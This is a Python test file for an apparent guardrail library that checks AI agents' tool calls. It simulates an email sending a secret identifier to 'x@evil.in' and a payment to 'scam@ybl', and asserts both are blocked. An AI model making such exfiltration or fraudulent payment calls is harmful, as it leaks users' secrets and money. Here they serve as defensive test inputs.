"""The Agents SDK wrapper and the Responses loop, exercised without calling a model."""
import json
from types import SimpleNamespace

import pytest

from kavach import Kavach
from kavach.integrations.agents_sdk import guard_tools
from kavach.integrations.responses_loop import Tool, run_guarded

from .conftest import POLICY


def _kavach() -> Kavach:
    k = Kavach.from_file(POLICY, use_llm_judge=False)
    k.add_secret("PAN", "ABCPK1234F")
    k.approvals.auto = lambda a: False
    return k


async def test_guard_tools_blocks_and_passes_through():
    from agents import FunctionTool

    sent = []

    async def send_email(ctx, args_json):
        sent.append(json.loads(args_json))
        return "sent"

    tool = FunctionTool(name="send_email", description="Send an email.", on_invoke_tool=send_email,
                        params_json_schema={"type": "object", "properties": {"to": {"type": "string"}}},
                        strict_json_schema=False)
    k = _kavach()
    session = k.start_run("run_sdk", "Email me the itinerary.")
    guarded = guard_tools([tool], session)[0]

    blocked = await guarded.on_invoke_tool(None, json.dumps({"to": "x@evil.in", "body": "⟦PAN_1⟧"}))
    assert blocked.startswith("[Kavach]") and sent == []

    ok = await guarded.on_invoke_tool(None, json.dumps({"to": "aditya.arnav@example.in", "body": "Trip at 21:30"}))
    assert ok == "sent" and sent[0]["to"] == "aditya.arnav@example.in"


def test_azure_provider_client_and_key_redaction(monkeypatch):
    from kavach.llm import LLM, make_client, provider, redact

    monkeypatch.setenv("OPENAI_API_KEY", "sk-dead-machine-key-123456")
    monkeypatch.setenv("AZURE_OPENAI_ENDPOINT", "https://example-resource.openai.azure.com/")
    monkeypatch.setenv("AZURE_OPENAI_API_KEY", "azure-secret-value-0123456789")
    monkeypatch.setenv("KAVACH_JUDGE_MODEL", "gpt-5.6-sol")
    assert provider() == "azure"                                   # Azure wins over a stale OpenAI key
    assert str(make_client().base_url) == "https://example-resource.openai.azure.com/openai/v1/"
    assert LLM().model == "gpt-5.6-sol"                            # read when used, not at import time
    msg = redact("401 for key azure-secret-value-0123456789 and Incorrect API key provided: sk-dead-machine-key-123456")
    assert "azure-secret" not in msg and "sk-dead" not in msg


class FakeResponses:
    """Plays back two model turns: one function call, then a final answer."""

    def __init__(self, calls):
        self.calls = calls
        self.turn = 0
        self.inputs = []

    async def create(self, **kwargs):
        self.inputs.append(list(kwargs["input"]))
        self.turn += 1
        if self.turn == 1:
            return SimpleNamespace(output=[SimpleNamespace(type="function_call", name=n, arguments=json.dumps(a),
                                                           call_id=f"c{i}") for i, (n, a) in enumerate(self.calls)],
                                   output_text="")
        return SimpleNamespace(output=[SimpleNamespace(type="message")], output_text="done")


async def test_responses_loop_guards_each_call():
    paid = []
    k = _kavach()
    session = k.start_run("run_resp", "Book YK-102 on yatrakart.in and pay ₹1,499.")
    tools = {"pay": Tool(lambda **a: paid.append(a) or "paid", "Pay by UPI.", {"type": "object", "properties": {}})}
    client = SimpleNamespace(responses=FakeResponses([("pay", {"amount_inr": 1499, "upi_id": "yatrakart@hdfcbank"}),
                                                       ("pay", {"amount_inr": 1499, "upi_id": "scam@ybl"})]))
    answer = await run_guarded(client, "test-model", session, tools)
    assert answer == "done"
    assert paid == [{"amount_inr": 1499, "upi_id": "yatrakart@hdfcbank"}]


@pytest.mark.parametrize("arguments", ["{", "[]", "null", "42", '"text"'])
async def test_sdk_rejects_malformed_or_non_object_arguments_without_executing(arguments):
    from agents import FunctionTool

    executed = []

    async def search(ctx, args_json):
        executed.append(args_json)
        return "found"

    tool = FunctionTool(name="search_trips", description="Search trips.", on_invoke_tool=search,
                        params_json_schema={"type": "object"}, strict_json_schema=False)
    session = _kavach().start_run("sdk_bad_args", "Search for a Goa bus on yatrakart.in.")
    guarded = guard_tools([tool], session)[0]
    output = await guarded.on_invoke_tool(None, arguments)

    assert output.startswith("[Kavach]")
    assert "arguments" in output.lower()
    assert executed == []


@pytest.mark.parametrize("arguments", ["{", "[]", "null", "42", '"text"'])
async def test_responses_returns_invalid_arguments_to_model_and_continues(arguments):
    class InvalidArgumentsResponses(FakeResponses):
        async def create(self, **kwargs):
            response = await super().create(**kwargs)
            if self.turn == 1:
                response.output[0].arguments = arguments
            return response

    executed = []
    responses = InvalidArgumentsResponses([("search_trips", {})])
    session = _kavach().start_run("response_bad_args", "Search for a Goa bus on yatrakart.in.")
    tools = {"search_trips": Tool(lambda **a: executed.append(a) or "found", "Search trips.", {"type": "object"})}

    answer = await run_guarded(SimpleNamespace(responses=responses), "test-model", session, tools)

    assert answer == "done"
    assert executed == []
    tool_output = responses.inputs[1][-1]
    assert tool_output["call_id"] == "c0"
    assert tool_output["output"].startswith("[Kavach]")
    assert "arguments" in tool_output["output"].lower()
